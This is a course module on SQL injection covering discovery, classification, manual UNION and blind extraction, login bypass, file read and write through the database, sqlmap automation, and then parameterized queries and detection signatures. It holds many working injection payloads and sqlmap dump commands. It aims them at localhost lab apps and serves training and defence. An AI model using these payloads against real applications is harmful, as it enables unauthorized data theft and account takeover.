# SQL Injection (SQLi)

Course: WEB-200 (Web Attacks with Kali Linux) · Module 06 · Level 200 (OSWA)

> SQL injection (SQLi) is what happens when an application builds a SQL statement by pasting
> attacker-influenced text straight into the query string, so that your input stops being a *value*
> the database compares against and becomes part of the *command* the database runs. Module 05
> (Database Enumeration) taught you how relational engines describe themselves — the `information_schema`
> catalog in MySQL, the `information_schema`/`pg_catalog` views in PostgreSQL, system functions like
> `version()` and `current_user`. This module is where you reach those catalogs **through a web app**:
> you learn to *discover* an injection (break the query, read the error, prove it with a true/false
> pair), *classify* it (in-band error-based and UNION-based; inferential boolean- and time-based blind;
> a note on out-of-band), and *exploit* it by hand with a repeatable methodology — count the columns,
> find a string column, pivot to the catalog, walk schema → tables → columns → data. You also bypass a
> login, read and write files where the database account permits it, and finally drive **sqlmap** to
> automate the grind *after* you can do it by hand. Everything runs against intentionally vulnerable
> apps you host on `localhost`: DVWA plus a small two-backend shop app so you can feel the MySQL and
> PostgreSQL dialect differences side by side. The module ends with the defences that actually close
> SQLi: parameterized queries, least privilege, and the detection signals SQLi leaves behind.

## Learning objectives

By the end of this module you can:

1. **Discover** a SQL injection point by breaking the query (error-based detection), by reasoning
   about the surrounding query *context* (quoted string vs. numeric vs. identifier), and by confirming
   with a **true/false probe pair** that changes the response in a way only SQL execution explains.
2. **Classify** a finding into the correct family — in-band (**error-based**, **UNION-based**),
   inferential/blind (**boolean-based**, **time-based**), or **out-of-band** — and explain which
   extraction technique each family forces you to use.
3. Run the **manual UNION methodology** end to end: determine the column count with `ORDER BY` and
   `UNION SELECT NULL,…`, locate an injectable **string** column, extract `version()`/`current_user`/
   current database, then enumerate **schema → tables → columns → data** through the catalog views.
4. Extract data through a **blind** channel: recover a value character-by-character with a
   **boolean** oracle, and **confirm** an otherwise invisible injection with a **time-based** delay —
   writing the MySQL and PostgreSQL forms of each.
5. Perform a **SQL authentication bypass**, and **read/write server files** through SQLi *where the
   database account's privileges allow it*, explaining exactly which privilege each action needs.
6. Drive **sqlmap** responsibly to confirm and accelerate findings you already understand, and specify
   the **defences and detection** that stop SQLi: parameterized queries/prepared statements, least
   privilege, input validation, safe error handling, WAF signatures, and query/anomaly logging.

## Background

### Why the bug exists: data crossing into code

A database query is a small program. When an application needs rows, it hands the engine a SQL string:

```sql
SELECT name, description, price FROM products WHERE name LIKE '%laptop%';
```

The developer meant `laptop` to be a **value** — a piece of data the `WHERE` clause compares against.
But if the application assembles that string by concatenation:

```php
$sql = "SELECT name, description, price FROM products WHERE name LIKE '%" . $_GET['search'] . "%'";
```

then whatever arrives in `search` is parsed by the database as part of the **statement**. Send
`laptop` and nothing is wrong. Send `' OR '1'='1` and the quote you typed closes the string literal
the developer opened, and the rest of your input is now SQL *syntax*, not SQL *data*. The engine has
no way to know the trailing bytes were "supposed" to be a product name — it only sees a statement, and
it runs it. That is the whole bug: **the boundary between code and data was drawn with string
concatenation, and the attacker erases it with a quote.**

This is the same class of flaw as XSS (Module 02) — attacker data reaching an interpreter as code —
but the interpreter here is the SQL engine, and the prize is the application's data store: credentials,
tokens, PII, and sometimes the host filesystem or command execution.

### The anatomy of an injectable query

To exploit (or defend) injection you reason about **where in the query your input lands**. Three
contexts cover almost everything you meet:

| Context | Developer's query fragment | What your input must do to break out |
|---------|----------------------------|--------------------------------------|
| **Quoted string** | `… WHERE name = '<INPUT>'` | supply a `'` to close the literal, inject SQL, then comment out or balance the trailing `'` |
| **Numeric** | `… WHERE id = <INPUT>` | no quote to escape — inject SQL directly after the number |
| **Identifier / clause** | `… ORDER BY <INPUT>`, `LIMIT <INPUT>` | no quote; often can't `UNION` here, but `ORDER BY` and error/boolean/time techniques work |

Most web inputs land in a **quoted string** context, so the first thing you try is a single quote.
The classic confirmation is that one quote causes an error or a changed response, and two quotes
(`''`) — a balanced, syntactically valid string — restore normal behaviour. That pair is the first
signal that you are inside a string literal.

### The attacker's grammar: comments, string building, and stacking

A handful of SQL primitives do the heavy lifting. They differ by engine, which is why you fingerprint
the backend early (see Module 05's `version()` work):

| Primitive | MySQL | PostgreSQL | Why you need it |
|-----------|-------|------------|-----------------|
| Line comment | `-- ` (dash-dash-**space**) or `#` | `--` | throw away the rest of the developer's query so your injection stays valid |
| Inline comment | `/* … */` | `/* … */` | comment mid-statement; MySQL also has versioned `/*! … */` |
| String concat | `CONCAT(a,b)` or `a b` (adjacent literals) | `a || b` or `CONCAT(a,b)` | build one output column out of several values |
| Substring | `SUBSTRING(s,pos,len)` / `MID` | `SUBSTRING(s FROM pos FOR len)` / `substr` | pull one character for a boolean oracle |
| ASCII of char | `ASCII(c)` | `ASCII(c)` | turn a character into a number to binary-search it |
| Current version | `@@version` / `version()` | `version()` | fingerprint the backend |
| Current user | `current_user()` / `user()` | `current_user` | know the privileges you are working with |
| Current DB | `database()` | `current_database()` | scope catalog queries to the right schema |
| Sleep/delay | `SLEEP(n)` | `pg_sleep(n)` | the time-based oracle |
| Conditional | `IF(cond, a, b)` | `CASE WHEN cond THEN a ELSE b END` | gate a delay or value on a true/false test |

> **The comment matters.** MySQL's single-line comment is `-- ` **with a trailing space** (or `#`).
> A bare `--laptop` is *not* a comment in MySQL. In URLs you will often write `-- -` (dash-dash-space-dash)
> so the required space survives trimming and is visible. PostgreSQL accepts bare `--`.

**Stacked queries** (`'; DROP TABLE users;-- `) run a *second* statement after a `;`. Whether they
work depends entirely on the **driver/API**, not the engine: PHP's `mysqli_query`/PDO `query` run one
statement by default, so stacking is usually unavailable through classic PHP+MySQL web paths, while
some PostgreSQL and SQL Server driver configurations allow it. Do not assume stacking; prove it.

### Classification — the map that tells you how to extract

How you *get data out* depends on what the application shows you back. This taxonomy is the core
mental model of the module:

```mermaid
flowchart TD
    A[Confirmed SQL injection] --> B{Does the app return query output<br/>or DB errors in the response?}
    B -->|Errors shown| C[In-band: ERROR-BASED<br/>leak data inside error messages]
    B -->|Query rows reflected| D[In-band: UNION-BASED<br/>append your own SELECT]
    B -->|No output, no errors,<br/>but response CHANGES| E{Does a true/false condition<br/>change the response?}
    E -->|Yes, visibly| F[Inferential: BOOLEAN-BASED BLIND<br/>ask yes/no, extract bit by bit]
    E -->|No visible change| G[Inferential: TIME-BASED BLIND<br/>gate a delay on the condition]
    B -->|No channel at all<br/>in the HTTP response| H[OUT-OF-BAND<br/>exfil via DNS/HTTP from the DB host]
```

- **In-band** techniques return the data over the *same* channel you injected on — the HTTP response.
  - **Error-based** makes the database put data *inside an error message* (e.g. forcing a type-cast or
    duplicate-key error that includes the value you want). Fast, but needs verbose errors reaching you.
  - **UNION-based** appends `UNION SELECT …` so your chosen columns ride back in the normal results
    table. The workhorse when results are reflected. Needs a known column count and compatible types.
- **Inferential / blind** techniques return *no data directly*; you reconstruct it from the app's
  behaviour, one yes/no answer at a time.
  - **Boolean-based** finds any observable difference between a *true* condition and a *false* one
    (a product shows vs. doesn't, text present vs. absent) and uses it as an oracle.
  - **Time-based** has no visible difference at all, so you make the database **pause** when a
    condition is true (`SLEEP`/`pg_sleep`) and read the answer off the response *time*.
- **Out-of-band (OOB)** is the fallback when the HTTP response tells you nothing and timing is
  unreliable: you coerce the DB host to make an outbound connection (DNS lookup, HTTP request) whose
  content carries the stolen data to a server you control. It needs specific, often-disabled features
  (MySQL UDF/`LOAD_FILE` to a UNC path on Windows, PostgreSQL extensions, Oracle `UTL_HTTP`), so it is
  situational. This module covers it conceptually; the hands-on work is in-band and blind on `localhost`.

## Technique walkthroughs

The walkthroughs use the lab's shop app. It exposes three sinks, each a different context:

- `GET /?search=<v>` → `… WHERE name LIKE '%<v>%'` — **quoted string**, errors shown, rows reflected.
- `GET /product.php?id=<v>` → `… WHERE id = '<v>'` — **quoted string**, *no* errors, "available"/"not found" only.
- `POST /login.php` → `… WHERE username='<u>' AND password='<md5(p)>'` — **quoted string**, auth decision.

### 1. Discovery: break it, read it, prove it

**Step 1 — break the query.** On the search field, submit a single quote:

```
GET /?search='
```

If the backend's error reaches you, you get something unmistakable:

```
SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; …
near '%'' at line 1
```

That one message is three findings at once: injection exists, the backend is **MySQL** (error code
`1064`, `SQLSTATE 42000`), and your input sits inside a `'…'` string (the stray `%'` in the message is
the tail of `LIKE '%'%'`). On the PostgreSQL instance the same quote yields
`SQLSTATE[42601] … unterminated quoted string` — same meaning, different dialect fingerprint.

**Step 2 — confirm it is really SQL, not a coincidence.** An error can have other causes. Prove
execution with a **true/false pair** that only SQL semantics can explain. In a quoted-string context:

```
GET /?search=laptop' AND '1'='1      → normal results   (TRUE  branch, query still valid)
GET /?search=laptop' AND '1'='2      → zero results      (FALSE branch, query still valid)
```

Both inputs are syntactically valid (you balanced the quote yourself with the trailing `'1'`), so the
*only* difference is the truth value `1=1` vs `1=2`. A response that tracks that truth value is proof
of injection even when no error is shown — and it is exactly the oracle you will later automate for
blind extraction. For numeric contexts the same idea is `?id=5 AND 1=1` vs `?id=5 AND 1=2`.

**Step 3 — recover the comment/termination.** Once confirmed, decide how to neutralise the developer's
trailing SQL. Either **comment it out** (`-- -` in MySQL, `--` in PostgreSQL) or **balance** it
(supply the closing quote the developer expected). Commenting is simpler and is what the rest of these
walkthroughs use.

### 2. UNION-based extraction (the manual workhorse)

`UNION` glues the rows of a second `SELECT` onto the first. Two rules: the two SELECTs must have the
**same number of columns**, and the columns you want to display must be **type-compatible** with the
originals in that position.

**Step 1 — column count with `ORDER BY`.** `ORDER BY n` sorts by the *n*-th selected column; ask for
a column that does not exist and the engine errors. Walk `n` up until it breaks:

```
/?search=laptop' ORDER BY 1-- -      → ok
/?search=laptop' ORDER BY 2-- -      → ok
/?search=laptop' ORDER BY 3-- -      → ok
/?search=laptop' ORDER BY 4-- -      → ERROR: Unknown column '4' in 'order clause'
```

The last value that works is the column count — **3** here. Cross-check with explicit NULLs (NULL is
type-compatible with anything, so it isolates *count* from *type* problems):

```
/?search=zzz' UNION SELECT NULL,NULL,NULL-- -      → valid (one extra, empty-ish row)
```

> Use a search term that matches **no** real product (`zzz`) so the only rows you see are *yours*.

**Step 2 — find an injectable string column.** Put a recognisable marker in each position; whichever
positions render your text back are the ones you can exfil strings through:

```
/?search=zzz' UNION SELECT 'AAA','BBB','CCC'-- -
```

On MySQL all three usually render. On **PostgreSQL** the third position maps to `price` (a `numeric`
column) and `'CCC'` triggers `invalid input syntax for type numeric` — so columns 1 and 2 are your
string outlets and column 3 must stay numeric (`1`, or `NULL`). This dialect strictness is a classic
UNION snag; the fix is to keep non-string columns numeric/NULL.

**Step 3 — fingerprint via UNION.** Now pull the Module 05 metadata functions into your string columns:

```
MySQL:      /?search=zzz' UNION SELECT @@version, current_user(), 1-- -
PostgreSQL: /?search=zzz' UNION SELECT version(), current_user, 1-- -
```

You now know the engine version, the DB account you are running as (which bounds what file/privilege
tricks are possible later), and — add `database()` / `current_database()` — the schema to target.

**Step 4 — enumerate schema → tables → columns.** This is Module 05's catalog work delivered over the
injection. Concatenate table and column names into your two string columns:

```
MySQL:
/?search=zzz' UNION SELECT table_name, column_name, 1
  FROM information_schema.columns WHERE table_schema=database()-- -

PostgreSQL:
/?search=zzz' UNION SELECT table_name, column_name, 1
  FROM information_schema.columns WHERE table_schema='public'-- -
```

Among the app's own tables you find one the UI never references — `flags(id,label,value)` — and a
`users(…,secret)` column. Those are your targets.

**Step 5 — dump the data.** Point the UNION at the discovered table:

```
/?search=zzz' UNION SELECT label, value, 1 FROM flags-- -
```

The planted value (`WEB200{union_based_…}`) comes back as a product "name/description". To return
many rows as one tidy column, group them with the engine's aggregator:

```
MySQL:      … UNION SELECT GROUP_CONCAT(username,0x3a,secret SEPARATOR 0x0a), NULL, 1 FROM users-- -
PostgreSQL: … UNION SELECT string_agg(username||':'||secret, E'\n'), NULL, 1 FROM users-- -
```

That is the complete in-band methodology: **count → string column → fingerprint → catalog → data.**

### 3. Boolean-based blind extraction

The `product.php?id=` sink reflects no rows and leaks no errors — it only ever says *"Product available"*
or *"No such product"*. That single bit is enough. It is your oracle: craft a condition, and the two
messages tell you whether it was true.

**Confirm the oracle** (you already know `id=1` exists):

```
/product.php?id=1' AND '1'='1-- -     → "Product available"   (TRUE)
/product.php?id=1' AND '1'='2-- -     → "No such product"     (FALSE)
```

**Extract a value one character at a time.** Ask "is character *k* of the admin's secret equal to
*X*?" by comparing its ASCII code, and binary-search the code (printable range 32–126, ~7 questions
per character):

```
MySQL:
/product.php?id=1' AND ASCII(SUBSTRING((SELECT secret FROM users WHERE username='admin'),1,1)) > 77-- -

PostgreSQL:
/product.php?id=1' AND ASCII(SUBSTRING((SELECT secret FROM users WHERE username='admin') FROM 1 FOR 1)) > 77-- -
```

"Product available" means the condition is true (the code is > 77), "No such product" means false.
Narrow with `>`, `<`, `=` until you have the character, increment the position, repeat. First find the
length with `LENGTH((SELECT secret …)) = n` so you know when to stop. This is slow by hand (which is
*why* sqlmap exists) but doing a few characters manually is what makes the automation make sense.

### 4. Time-based blind confirmation

Some sinks give you *no* observable difference — same page, same length, whatever the condition. Then
you make the database **spend time** when your condition is true and read the answer off the clock.

```
MySQL:
/product.php?id=1' AND IF(1=1, SLEEP(3), 0)-- -                         → response hangs ~3s (TRUE)
/product.php?id=1' AND IF(1=2, SLEEP(3), 0)-- -                         → immediate            (FALSE)

PostgreSQL:
/product.php?id=1' AND CASE WHEN (1=1) THEN pg_sleep(3) ELSE pg_sleep(0) END IS NOT NULL-- -   → ~3s
/product.php?id=1';SELECT pg_sleep(3)-- -                               → only if stacking is allowed
```

Swap the constant condition for a data test and you have a time oracle identical in logic to the
boolean one:

```
MySQL:
/product.php?id=1' AND IF(ASCII(SUBSTRING((SELECT secret FROM users WHERE username='admin'),1,1))>77, SLEEP(3), 0)-- -
```

Measure with `curl -s -o /dev/null -w '%{time_total}\n'`. Always baseline the normal response time
first and keep the delay well above network jitter (3–5s), because a false "slow" reading corrupts the
whole extraction.

### 5. Authentication bypass

The login builds `… WHERE username='<u>' AND password='<md5(p)>'`. The password field is hashed before
it reaches the query (so it is awkward to inject through), but `username` is concatenated raw. Comment
the password check away:

```
username:  admin'-- -
password:  anything
```

The query becomes `… WHERE username='admin'-- -' AND password='…'` — everything from `-- -` is a
comment, so the engine authenticates you as whatever row matches `username='admin'`: the admin. You
never knew or guessed a password. Variants when you don't know a username: `' OR 1=1-- -` (returns the
first row — often an admin), or target a role directly, `' OR role='admin'-- -`. The reason this works
is identical to every other injection: the username stopped being a value and became logic.

### 6. Reading and writing files — *where the DB account permits it*

File access is not a property of SQLi; it is a property of the **database account's privileges**. Two
contrasting cases the lab lets you feel:

**MySQL** needs the global `FILE` privilege *and* the target path inside `secure_file_priv`. The app's
`webapp` account has been granted `FILE` in the lab (many real deployments have not), and MySQL 8's
default `secure_file_priv` is `/var/lib/mysql-files/`:

```
Read:  /?search=zzz' UNION SELECT LOAD_FILE('/var/lib/mysql-files/planted_secret.txt'), NULL, 1-- -
Write: … ' UNION SELECT 'pwned',NULL,1 INTO OUTFILE '/var/lib/mysql-files/proof.txt'-- -
```

If `webapp` lacked `FILE`, both return NULL / error — which is the mitigation working. Writing matters
because if the DB can write into a web-served directory, `INTO OUTFILE '/var/www/html/shell.php'` is a
webshell and full RCE; the lab keeps the writable path off the web root deliberately.

**PostgreSQL** gives file access only to a **superuser** (or a member of `pg_read_server_files`). In
the lab the `webapp` role *is* a superuser — the default for `POSTGRES_USER` in the official image, and
a realistic, dangerous misconfiguration — so file read works directly:

```
Read:  /?search=zzz' UNION SELECT pg_read_file('/planted_secret.txt'), NULL, 1-- -
```

A PostgreSQL superuser can go further (`COPY … FROM PROGRAM 'cmd'` is command execution). The single
most effective fix for both engines is the same and is the whole point of the exercise: **the
application must not connect as a privileged/file-capable account.**

### 7. Automating with sqlmap — *after* you can do it by hand

sqlmap automates every technique above: it fingerprints the backend, finds injectable params, picks
the best technique, counts columns, and extracts with tuned boolean/time oracles far faster than you
can type. Use it to **confirm and accelerate**, never as a substitute for understanding — on an exam
or a real test you must be able to explain and reproduce every row it pulls.

```bash
# Point sqlmap at the exact request. --batch answers prompts with defaults.
sqlmap -u "http://localhost:8081/?search=laptop" -p search --batch

# Enumerate like Module 05, but driven through the injection:
sqlmap -u "http://localhost:8081/?search=laptop" -p search --batch --dbs
sqlmap -u "http://localhost:8081/?search=laptop" -p search --batch -D shopdb --tables
sqlmap -u "http://localhost:8081/?search=laptop" -p search --batch -D shopdb -T users --dump

# Blind sink — let sqlmap grind the boolean/time oracle for you:
sqlmap -u "http://localhost:8081/product.php?id=1" -p id --batch --technique=BT --dump -D shopdb -T users
```

Capture complex requests (POST bodies, cookies, headers) from Burp with `Save item` and feed the file
with `sqlmap -r request.txt`. Keep `--risk`/`--level` low unless needed — higher values send more and
more invasive payloads. **Scope discipline:** sqlmap is loud and can modify data; run it only against
systems you own, which in this course means your `localhost` containers.

## Tools reference

| Tool | Role in SQLi work | Key flags / usage | One-line example |
|------|-------------------|-------------------|------------------|
| **Browser + dev tools** | Manual probing, reading reflected rows and errors | view-source, Network tab | paste `?search='` and read the error |
| **Burp Suite / ZAP** | Intercept, tamper every param, Repeater for iterating payloads | Proxy → Repeater; `Save item` for sqlmap `-r` | resend a tweaked `UNION SELECT` without retyping |
| **curl** | Scripted probing; essential for **timing** blind | `-s -o /dev/null -w '%{time_total}'`, `--data`, `-G --data-urlencode` | `curl -s -G 'http://localhost:8081/' --data-urlencode "search=zzz' UNION SELECT @@version,NULL,1-- -"` |
| **sqlmap** | Automated detect + exploit of every technique | `-u`,`-p`,`-r`,`--dbs/-D/-T/-C/--dump`,`--technique`,`--batch`,`--level/--risk`,`--current-user`,`--file-read` | `sqlmap -u '…?search=laptop' -p search --batch --dbs` |
| **ffuf / wfuzz** | Fuzz params for injectable points at scale (course-wide tooling) | `-w`, `-mc`, `-fr`, `FUZZ` marker | fuzz a param list looking for SQL error strings |
| **mysql / psql clients** | Verify ground truth, learn dialects, test payloads directly | `mysql -h 127.0.0.1 -u …`, `psql -h 127.0.0.1 …` | confirm what a `UNION` *should* return |

## Common pitfalls

- **The MySQL comment needs a space.** `--` alone is not a comment in MySQL; use `-- ` (trailing
  space) or `#`. In a URL write `-- -` so the space is preserved and visible. This single mistake
  accounts for most "my UNION doesn't work" moments.
- **Guessing the context.** Not every input is a quoted string. Try the quote, but if a numeric sink
  errors on a quote, drop it — the injection is `5 AND 1=1`, not `5' AND 1=1`. Let the errors and the
  true/false pair tell you the context instead of assuming.
- **URL-encoding.** `#`, `&`, `+`, `/`, spaces and `%` have meaning in a URL. Encode payloads you put
  in the query string (`#`→`%23`, space→`%20`, `&`→`%26`), or send them through Burp/`--data-urlencode`
  where the raw bytes survive.
- **Column-type mismatches in UNION.** PostgreSQL (and SQL Server) refuse a string in a numeric column
  position. Put `NULL` or a number there, and keep your exfil strings in the text columns you proved in
  step 2.
- **Matching real rows into your UNION output.** If your base `WHERE` matches real products, you can't
  tell app rows from injected rows. Use a search term that matches nothing (`zzz`) so only your row
  returns.
- **Noisy time-based readings.** Network jitter and a busy host produce false "slow" responses.
  Baseline first, use a 3–5s delay, and re-test any character whose timing is ambiguous — one bad bit
  corrupts the rest of the string.
- **Assuming stacked queries work.** `; DROP …` depends on the driver, not the engine. Most PHP+MySQL
  web paths run one statement per call. Prove stacking before relying on it.
- **Treating sqlmap output as understanding.** If you can't explain *why* a payload worked, you can't
  reproduce it when sqlmap is blocked by a filter, and you can't defend it. Hand-derive first.
- **Over-broad sqlmap runs.** High `--level`/`--risk` and `--dump-all` are loud and can write data.
  Scope narrowly and only to systems you own.

## Detection and mitigation

SQLi is close to *fully preventable* in code; the controls below are layered so that a gap in one is
caught by the next.

**1. Parameterized queries / prepared statements — the real fix.** Send the SQL and the data to the
engine *separately*, so user input can never be parsed as code. The query text is fixed; values ride
in bound placeholders:

```php
// PHP PDO — safe
$stmt = $pdo->prepare('SELECT name, price FROM products WHERE name LIKE ?');
$stmt->execute(['%' . $search . '%']);
```
```python
# Python (psycopg / sqlite3) — safe; NEVER %-format the SQL string
cur.execute("SELECT name, price FROM products WHERE id = %s", (pid,))
```

Use the ORM's parameter binding (SQLAlchemy, Django ORM, Hibernate, Eloquent) rather than raw string
SQL. Note placeholders bind **values**, not **identifiers** — a dynamic table/column or `ORDER BY`
direction must be validated against an allow-list, never concatenated.

**2. Least privilege (bounds the blast radius).** The application's DB account should have only the
rights it needs: `SELECT`/`INSERT`/`UPDATE`/`DELETE` on its own schema and nothing more. **No `FILE`
privilege, not a superuser, no DDL.** A least-privileged account turns a catastrophic RCE-via-file-write
into, at worst, a read of data the app already exposes — and it is exactly what disabled the file
tricks in walkthrough 6. Run the DB engine itself as an unprivileged OS user.

**3. Input validation (defence-in-depth, not the fix).** Validate type, length, format and range at
the boundary — an `id` should be a positive integer, an email should match an email pattern. This
shrinks the attack surface but can always be contextually bypassed, so it *complements* parameterization
and never replaces it. Prefer allow-lists over blocklists.

**4. Safe error handling.** Never return raw database errors to the client — they hand attackers the
backend type, SQL fragments, and error-based exfil channels. Log the detail server-side; return a
generic message. (The blind sinks in this lab are "harder" precisely because they do this.)

**5. WAF signatures (buys time, not safety).** A WAF can flag and block common SQLi patterns —
`UNION SELECT`, `' OR '1'='1`, `information_schema`, `SLEEP(`, `pg_sleep`, stacked `;`, comment
sequences, and encoded variants. Treat it as a speed bump that catches scanners and noise: encoding,
comment-splitting (`UN/**/ION`), and case tricks bypass naive rules. A WAF never substitutes for
parameterized queries.

**6. Query and anomaly logging (detection).** SQLi leaves signals you can hunt:
- **Application/DB logs:** syntax-error spikes (`1064`/`42601`/`42000`), queries referencing
  `information_schema`/`pg_catalog`, `UNION SELECT`, `ORDER BY <large n>`, `SLEEP`/`pg_sleep`,
  `LOAD_FILE`/`pg_read_file`/`INTO OUTFILE`, and bursts of near-identical requests differing by one
  number (the signature of a boolean/time extraction).
- **Response-time outliers** on one endpoint/param (time-based blind) and **response-size/row-count
  oscillation** tracking a true/false pattern (boolean blind).
- **Volume:** one client issuing thousands of requests to a single parameter is almost always
  automated extraction (sqlmap). Rate-limit, alert, and correlate with the error-rate spike.
Feed these to your SIEM/IDS; a parameterized app that *also* alerts on `information_schema` references
catches the attempt as well as surviving it.

## Key takeaways

- SQLi is one root cause: **input concatenated into a query becomes code.** Everything else is a
  consequence of that and of what the app shows you back.
- **Discovery is break → read → prove.** Break with a quote, read the error (it fingerprints the
  engine and the context), prove execution with a true/false pair — which also seeds every blind attack.
- **Classification dictates technique:** errors shown → error-based; rows reflected → UNION; a visible
  true/false difference → boolean blind; nothing but timing → time-based blind; no channel at all →
  out-of-band.
- The manual UNION methodology is fixed and portable: **count columns → find a string column →
  fingerprint → walk the catalog (schema→tables→columns) → dump.** It is Module 05's enumeration
  delivered through the web app.
- **Privilege is everything for impact.** Auth bypass needs only injection; file read/write and RCE
  need a file-capable or superuser DB account. Least privilege is the control that caps the damage.
- **Learn it by hand, then let sqlmap scale it** — and only against systems you own.
- The fix is **parameterized queries**, backed by least privilege, input validation, safe errors, a
  WAF, and logging that alerts on the signatures above.

## Further reading

- OWASP, *SQL Injection* and *SQL Injection Prevention Cheat Sheet* — https://owasp.org/www-community/attacks/SQL_Injection
- OWASP Testing Guide — *Testing for SQL Injection* (WSTG-INPV-05) and its blind/UNION sub-tests.
- PortSwigger Web Security Academy — *SQL injection* topic (UNION, blind boolean/time, OOB labs).
- MITRE CWE-89: *Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection')* — https://cwe.mitre.org/data/definitions/89.html
- MITRE ATT&CK T1190: *Exploit Public-Facing Application*.
- MySQL Reference Manual: *String Functions*, *`LOAD_FILE()`*, *`secure_file_priv`*, *Comment Syntax*.
- PostgreSQL docs: *System Information Functions* (`version`, `current_user`), `pg_read_file`, `COPY`.
- sqlmap user manual — https://github.com/sqlmapproject/sqlmap/wiki/Usage
